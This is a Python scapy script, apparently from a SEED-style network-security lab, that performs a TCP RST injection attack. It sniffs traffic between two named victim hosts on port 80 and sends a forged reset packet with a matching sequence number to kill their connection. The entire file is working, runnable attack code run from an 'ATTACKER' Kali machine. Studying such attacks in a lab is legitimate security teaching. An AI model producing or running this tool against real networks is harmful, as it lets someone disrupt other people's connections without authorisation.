#!/usr/bin/env python3
"""
ThreatForge - TCP RST Injection Attack
Run this on the ATTACKER machine (Kali).

Sniffs an active TCP connection between two hosts, then injects a forged
RST packet with a sequence number inside the current window, killing the
connection from a third party's perspective (classic blind/in-path RST attack).

Usage:
    sudo python3 rst_injection.py
"""

from scapy.all import sniff, Ether, IP, TCP, sendp

VICTIM_A_IP = "192.168.137.188"   # SEED A
VICTIM_B_IP = "192.168.137.152"   # SEED B
VICTIM_A_MAC = "08:00:27:dd:a1:1d"
VICTIM_B_MAC = "08:00:27:e3:5a:40"
ATTACKER_IFACE = "eth0"

TARGET_PORT = 80   # the port the live connection is using


def inject_rst(pkt):
    if not (pkt.haslayer(IP) and pkt.haslayer(TCP)):
        return

    ip = pkt[IP]
    tcp = pkt[TCP]

    involved = {ip.src, ip.dst} == {VICTIM_A_IP, VICTIM_B_IP}
    if not involved or TARGET_PORT not in (tcp.sport, tcp.dport):
        return

    forged_seq = tcp.seq + len(tcp.payload)
    dst_mac = VICTIM_B_MAC if ip.dst == VICTIM_B_IP else VICTIM_A_MAC

    eth = Ether(dst=dst_mac)
    rst = IP(src=ip.src, dst=ip.dst) / TCP(
        sport=tcp.sport, dport=tcp.dport, flags="R", seq=forged_seq
    )
    sendp(eth / rst, iface=ATTACKER_IFACE, verbose=False)
    print(f"[*] Injected RST: {ip.src}:{tcp.sport} -> {ip.dst}:{tcp.dport} (seq={forged_seq})")


if __name__ == "__main__":
    print(f"[*] Watching for TCP traffic between {VICTIM_A_IP} and {VICTIM_B_IP} on port {TARGET_PORT}...")
    print("[*] Will inject a RST on the first matching packet seen. Ctrl+C to stop.")
    sniff(
        filter=f"tcp port {TARGET_PORT}",
        prn=inject_rst,
        store=False,
        count=1,
        iface=ATTACKER_IFACE,
    )
